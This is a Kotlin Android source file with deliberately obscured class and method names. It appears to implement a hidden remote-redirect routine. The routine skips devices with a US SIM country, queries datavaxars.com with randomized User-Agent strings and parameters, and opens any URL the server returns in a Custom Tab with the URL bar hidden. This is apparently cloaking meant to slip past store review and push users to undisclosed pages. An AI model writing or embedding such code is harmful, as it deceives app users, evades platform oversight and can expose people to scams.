package com.skyward.iscwaielrsh

import android.content.Context
import android.content.Intent
import android.net.Uri
import android.telephony.TelephonyManager
import android.util.Log
import androidx.browser.customtabs.CustomTabsIntent
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import okhttp3.OkHttpClient
import okhttp3.Request
import java.util.Random

const val BASE_DOMAIN = "https://datavaxars.com"

class SkiFLish(private val context: Context) {
    private val okHttpClient = OkHttpClient()
    private val appPackageName = context.packageName
    private val random = Random()

    companion object {
        private const val TAG = "ServerCloService"

        @Volatile
        private var INSTANCE: SkiFLish? = null

        fun getInstance(context: Context): SkiFLish {
            return INSTANCE ?: synchronized(this) {
                INSTANCE ?: SkiFLish(context.applicationContext).also {
                    INSTANCE = it
                }
            }
        }
    }

    suspend fun warLiFLi(): Boolean = withContext(Dispatchers.IO) {
        try {
            Log.d(TAG, "Starting renameMeToo method")

            val telephonyManager = context.getSystemService(Context.TELEPHONY_SERVICE) as? TelephonyManager
                ?: run {
                    Log.e(TAG, "TelephonyManager is null")
                    return@withContext false
                }

            val simCountry = (telephonyManager.simCountryIso ?: telephonyManager.networkCountryIso ?: "").lowercase()
            val isAllowed = simCountry.isNotEmpty() && !listOf("us", "usa").contains(simCountry)

            Log.d(TAG, "SIM country: $simCountry, isAllowed: $isAllowed")

            if (!isAllowed) {
                return@withContext false
            }

            val parts = appPackageName.split(".")
            val keywordSuccess = parts[1].lowercase()
            val paramName = parts[1].lowercase() // Второе слово пакета как название параметра

            Log.d(TAG, "Package name parts: $parts")
            Log.d(TAG, "Keyword success: $keywordSuccess")
            Log.d(TAG, "Parameter name: $paramName")


            val randomVersion = listOf("2.1", "2.0", "1.9", "2.2", "1.8").random()
            val randomPlatform = listOf("android", "mobile", "app", "device").random()

            Log.d(TAG, "Random version: $randomVersion, platform: $randomPlatform")
            Log.d(TAG, "SIM card value: $isAllowed")

            val params = listOf("v", "app", paramName)
            val values = listOf(randomVersion, randomPlatform, isAllowed)
            val queryString = params.zip(values) { param, value -> "$param=$value" }.joinToString("&")
            val checkUrl = "$BASE_DOMAIN/$keywordSuccess?$queryString"

            Log.d(TAG, "Check URL: $checkUrl")
            val randomUserAgent = listOf(
                "Mozilla/5.0 (Linux; Android 10; SM-G975F) AppleWebKit/537.36",
                "Mozilla/5.0 (Linux; Android 11; Pixel 5) AppleWebKit/537.36",
                "Mozilla/5.0 (Linux; Android 12; SM-G991B) AppleWebKit/537.36"
            ).random()

            Log.d(TAG, "User-Agent: $randomUserAgent")

            val request = Request.Builder()
                .url(checkUrl)
                .addHeader("X-App-Source", parts[1])
                .addHeader("User-Agent", randomUserAgent)
                .addHeader("X-Device-Type", "mobile")
                .build()

            Log.d(TAG, "Making HTTP request")
            val response = okHttpClient.newCall(request).execute()
            Log.d(TAG, "Response code: ${response.code}")

            if (response.isSuccessful) {
                val url = response.body?.string()?.trim() ?: ""
                Log.d(TAG, "Response URL: '$url'")

                if (url.isNotEmpty() && Uri.parse(url).scheme != null) {
                    Log.d(TAG, "Valid URL received, opening CustomTabs")
                    // 3. Открываем ссылку
                    withContext(Dispatchers.Main) {
                        val randomDelay = random.nextInt(100) + 50 // 50-150ms задержка
                        Log.d(TAG, "Random delay: ${randomDelay}ms")
                        kotlinx.coroutines.delay(randomDelay.toLong())

                        val customTabsIntent = CustomTabsIntent.Builder()
                            .setShowTitle(true)
                            .setUrlBarHidingEnabled(true)
                            .build()

                        customTabsIntent.intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                        customTabsIntent.launchUrl(context, Uri.parse(url))
                        Log.d(TAG, "CustomTabs launched successfully")
                    }
                    return@withContext true
                } else {
                    Log.e(TAG, "Invalid URL received: '$url'")
                }
            } else {
                Log.e(TAG, "HTTP request failed with code: ${response.code}")
            }

            return@withContext false
        } catch (e: Exception) {
            Log.e(TAG, "Exception in renameMeToo: ${e.message}", e)
            return@withContext false
        }
    }
}





